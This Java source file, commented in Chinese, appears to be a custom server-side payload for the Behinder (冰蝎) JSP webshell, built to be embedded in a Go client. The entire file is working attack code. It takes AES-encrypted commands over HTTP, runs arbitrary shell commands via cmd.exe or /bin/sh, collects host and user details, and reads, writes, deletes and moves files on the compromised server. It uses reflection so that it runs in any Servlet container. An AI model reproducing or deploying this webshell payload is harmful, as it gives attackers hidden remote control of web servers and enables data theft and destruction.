/*
 * U.java —— 冰蝎 JSP 引擎的服务端载荷（编译成 U.class 内嵌进 Go 二进制）。
 *
 * 为什么不用冰蝎自带的 Cmd.class / FileOperation.class：那套载荷的参数是
 * 客户端用 ASM 往 <clinit> 里注入字节码“烙”进常量池的，Go 侧要复刻就得实现
 * 半个 ASM。这里改成「载荷固定、参数随请求走」，一次编译永久复用：
 *
 *   请求体 = base64(AES-128-ECB(json…))  ← shell.jsp 用 readLine 读第一行
 *          + "\n" + base64(参数块)         ← 第二行，载荷自己 readLine 取
 *   参数块 = 每行 key:base64(rawValue)     ← 文本字段就是 UTF-8 字节
 *   响应体 = base64(AES-128-ECB("status:base64\nmsg:base64"))
 *
 * 全程只用反射访问 PageContext / HttpServletRequest / HttpServletResponse，
 * 编译时不需要 servlet-api.jar，运行时在任意 Servlet 容器里都能跑。
 */
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.InputStream;
import java.io.RandomAccessFile;
import java.lang.reflect.Method;
import java.net.InetAddress;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.HashMap;
import java.util.Map;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;

public class U {
    private static final String MARK = "~~~~~~";
    // 手写 base64：不依赖 java.util.Base64（Java 8+），这样类文件版本可以压到
    // Java 5（major 49），与冰蝎官方载荷的兼容面一致。
    private static final String B64S = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    private static final String B64C = B64S;

    public boolean equals(Object ctx) {
        String key = "";
        Object resp = null;
        try {
            Object req = call0(ctx, "getRequest");
            resp = call0(ctx, "getResponse");
            String hk = hdr(req, "X-Bh-K");
            if (hk != null && hk.length() == 16) key = hk;
            Map<String, byte[]> p = parse(paramsText(req));
            String act = str(p, "act");
            byte[] msg;
            if ("cmd".equals(act)) msg = cmd(str(p, "cmd")).getBytes("UTF-8");
            else if ("info".equals(act)) msg = info(req).getBytes("UTF-8");
            else if ("ls".equals(act)) msg = ls(str(p, "path")).getBytes("UTF-8");
            else if ("size".equals(act)) msg = size(str(p, "path")).getBytes("UTF-8");
            else if ("read".equals(act)) msg = read(str(p, "path"), num(p, "off"), num(p, "n"));
            else if ("write".equals(act)) msg = write(str(p, "path"), num(p, "off"), bytes(p, "data")).getBytes("UTF-8");
            else if ("rm".equals(act)) msg = rm(str(p, "path")).getBytes("UTF-8");
            else if ("mkdir".equals(act)) msg = mkdir(str(p, "path")).getBytes("UTF-8");
            else if ("mv".equals(act)) msg = mv(str(p, "path"), str(p, "to")).getBytes("UTF-8");
            else throw new Exception("未知动作: " + act);
            reply(resp, key, "success", msg);
        } catch (Throwable t) {
            try {
                reply(resp, key, "fail", ("ERR: " + t).getBytes("UTF-8"));
            } catch (Throwable t2) {
                // 连回包都发不出去就只能放弃（上层会按空响应报错）
            }
        }
        return true;
    }

    // ---------------------------------------------------------------- 参数与回包

    private static String paramsText(Object req) throws Exception {
        String header = hdr(req, "X-Bh-P");
        try {
            Object reader = call0(req, "getReader");
            String line2 = (String) reader.getClass().getMethod("readLine", new Class[0]).invoke(reader, new Object[0]);
            if (line2 != null && line2.length() > 0) {
                return new String(b64d(line2), "UTF-8");
            }
        } catch (Throwable ignore) {
            // 请求体第二行读不到就退回请求头（短参数一定带在头上）
        }
        if (header != null && header.length() > 0) {
            return new String(b64d(header), "UTF-8");
        }
        throw new Exception("读不到参数块（trailer 与 X-Bh-P 均为空）");
    }

    private static Map<String, byte[]> parse(String text) {
        Map<String, byte[]> m = new HashMap<String, byte[]>();
        for (String line : text.split("\n")) {
            if (line.length() == 0) continue;
            int i = line.indexOf(':');
            if (i <= 0) continue;
            try {
                m.put(line.substring(0, i), b64d(line.substring(i + 1)));
            } catch (Throwable ignore) {
            }
        }
        return m;
    }

    private static void reply(Object resp, String key, String status, byte[] msg) throws Exception {
        String body = "status:" + b64e(status.getBytes("UTF-8")) + "\nmsg:" + b64e(msg);
        byte[] enc = aes(body.getBytes("UTF-8"), key.getBytes("UTF-8"));
        Object writer = call0(resp, "getWriter");
        writer.getClass().getMethod("print", new Class[] {String.class})
              .invoke(writer, new Object[] {b64e(enc)});
    }

    // ---------------------------------------------------------------- 动作

    private static String cmd(String c) throws Exception {
        boolean win = System.getProperty("os.name").toLowerCase().indexOf("win") >= 0;
        String[] arr = win ? new String[] {"cmd.exe", "/c", c} : new String[] {"/bin/sh", "-c", c};
        ProcessBuilder pb = new ProcessBuilder(arr);
        pb.redirectErrorStream(true);
        Process pr = pb.start();
        InputStream in = pr.getInputStream();
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int n;
        while ((n = in.read(buf)) > 0) bos.write(buf, 0, n);
        pr.waitFor();
        return new String(bos.toByteArray(), win ? "GBK" : "UTF-8");
    }

    private static String info(Object req) throws Exception {
        String os = System.getProperty("os.name");
        String arch = System.getProperty("os.arch").indexOf("64") >= 0 ? "64" : "32";
        String user = System.getProperty("user.name");
        String dir = System.getProperty("user.dir");
        String root = dir;
        String ip = "";
        String sw = "";
        String host = "";
        try { ip = "" + call0(req, "getLocalAddr"); } catch (Throwable ignore) { }
        try {
            Object ctx = call0(req, "getServletContext");
            Object real = ctx.getClass().getMethod("getRealPath", new Class[] {String.class})
                    .invoke(ctx, new Object[] {"/"});
            if (real != null) root = (String) real;
            Object si = ctx.getClass().getMethod("getServerInfo", new Class[0]).invoke(ctx, new Object[0]);
            if (si != null) sw = (String) si;
        } catch (Throwable ignore) {
        }
        try { host = InetAddress.getLocalHost().getHostName(); } catch (Throwable ignore) { }
        StringBuilder sb = new StringBuilder();
        sb.append("OsInfo:").append(b64e(os.getBytes("UTF-8"))).append('\n');
        sb.append("ProcessArch:").append(b64e(arch.getBytes("UTF-8"))).append('\n');
        sb.append("CurrentUser:").append(b64e(user.getBytes("UTF-8"))).append('\n');
        sb.append("CurrentDir:").append(b64e(dir.getBytes("UTF-8"))).append('\n');
        sb.append("FileRoot:").append(b64e(root.getBytes("UTF-8"))).append('\n');
        sb.append("LocalIp:").append(b64e(ip.getBytes("UTF-8"))).append('\n');
        sb.append("ServerSoftware:").append(b64e(sw.getBytes("UTF-8"))).append('\n');
        sb.append("Hostname:").append(b64e(host.getBytes("UTF-8")));
        return sb.toString();
    }

    private static String ls(String path) throws Exception {
        File d = (path == null || path.length() == 0) ? new File(System.getProperty("user.dir")) : new File(path);
        if (!d.isDirectory()) throw new Exception("目录不存在: " + path);
        File[] fs = d.listFiles();
        if (fs == null) throw new Exception("无法读取目录（权限？）: " + path);
        SimpleDateFormat f = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss");
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < fs.length; i++) {
            File x = fs[i];
            sb.append(b64e(x.getName().getBytes("UTF-8"))).append('|');
            sb.append(x.isDirectory() ? 0 : x.length()).append('|');
            sb.append(x.isDirectory() ? 1 : 0).append('|');
            sb.append(b64e(f.format(new Date(x.lastModified())).getBytes("UTF-8"))).append('|');
            sb.append(b64e((x.isDirectory() ? "drwxr-xr-x" : "-rw-r--r--").getBytes("UTF-8"))).append('\n');
        }
        return sb.toString();
    }

    private static String size(String path) throws Exception {
        File f = new File(path);
        if (!f.exists()) throw new Exception("文件不存在: " + path);
        return "" + f.length();
    }

    private static byte[] read(String path, long off, long n) throws Exception {
        RandomAccessFile raf = new RandomAccessFile(new File(path), "r");
        try {
            long len = raf.length();
            if (off >= len) return new byte[0];
            long want = (n <= 0 || off + n > len) ? (len - off) : n;
            byte[] out = new byte[(int) want];
            raf.seek(off);
            raf.readFully(out);
            return out;
        } finally {
            raf.close();
        }
    }

    private static String write(String path, long off, byte[] data) throws Exception {
        File f = new File(path);
        RandomAccessFile raf = new RandomAccessFile(f, "rw");
        try {
            raf.seek(off);
            raf.write(data);
            return "" + raf.length();
        } finally {
            raf.close();
        }
    }

    private static String rm(String path) throws Exception {
        File f = new File(path);
        if (!f.exists()) throw new Exception("不存在: " + path);
        if (!f.delete()) throw new Exception("删除失败: " + path);
        return "ok";
    }

    private static String mkdir(String path) throws Exception {
        File f = new File(path);
        if (f.isDirectory()) throw new Exception("目录已存在: " + path);
        if (!f.mkdirs()) throw new Exception("创建失败: " + path);
        return "ok";
    }

    private static String mv(String path, String to) throws Exception {
        File f = new File(path);
        if (!f.exists()) throw new Exception("不存在: " + path);
        if (!f.renameTo(new File(to))) throw new Exception("重命名失败: " + path + " -> " + to);
        return "ok";
    }

    // ---------------------------------------------------------------- 基础工具

    private static Object call0(Object o, String m) throws Exception {
        return o.getClass().getMethod(m, new Class[0]).invoke(o, new Object[0]);
    }

    private static String hdr(Object req, String name) {
        try {
            Object v = req.getClass().getMethod("getHeader", new Class[] {String.class})
                    .invoke(req, new Object[] {name});
            return v == null ? null : (String) v;
        } catch (Throwable t) {
            return null;
        }
    }

    private static String str(Map<String, byte[]> p, String k) {
        byte[] v = p.get(k);
        if (v == null) return "";
        try {
            return new String(v, "UTF-8");
        } catch (Throwable t) {
            return "";
        }
    }

    private static byte[] bytes(Map<String, byte[]> p, String k) {
        byte[] v = p.get(k);
        return v == null ? new byte[0] : v;
    }

    private static long num(Map<String, byte[]> p, String k) {
        try {
            return Long.parseLong(str(p, k).trim());
        } catch (Throwable t) {
            return 0;
        }
    }

    private static byte[] aes(byte[] data, byte[] key) throws Exception {
        Cipher c = Cipher.getInstance("AES/ECB/PKCS5Padding");
        c.init(Cipher.ENCRYPT_MODE, new SecretKeySpec(key, "AES"));
        return c.doFinal(data);
    }

    private static byte[] b64d(String s) throws Exception {
        StringBuilder clean = new StringBuilder();
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            if (c == '=' || c == '\n' || c == '\r' || c == ' ' || c == '\t' || c == 0) continue;
            clean.append(c);
        }
        int n = clean.length();
        byte[] out = new byte[n * 3 / 4];
        int oi = 0, acc = 0, bits = 0;
        for (int i = 0; i < n; i++) {
            int v = B64C.indexOf(clean.charAt(i));
            if (v < 0) throw new Exception("base64 非法字符: " + clean.charAt(i));
            acc = (acc << 6) | v;
            bits += 6;
            if (bits >= 8) {
                bits -= 8;
                out[oi++] = (byte) ((acc >> bits) & 0xFF);
                acc &= (1 << bits) - 1;
            }
        }
        if (oi == out.length) return out;
        byte[] r = new byte[oi];
        System.arraycopy(out, 0, r, 0, oi);
        return r;
    }

    private static String b64e(byte[] b) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < b.length; i += 3) {
            int b0 = b[i] & 0xFF;
            int b1 = i + 1 < b.length ? b[i + 1] & 0xFF : 0;
            int b2 = i + 2 < b.length ? b[i + 2] & 0xFF : 0;
            sb.append(B64C.charAt(b0 >> 2));
            sb.append(B64C.charAt(((b0 & 3) << 4) | (b1 >> 4)));
            sb.append(i + 1 < b.length ? B64C.charAt(((b1 & 15) << 2) | (b2 >> 6)) : '=');
            sb.append(i + 2 < b.length ? B64C.charAt(b2 & 63) : '=');
        }
        return sb.toString();
    }
}
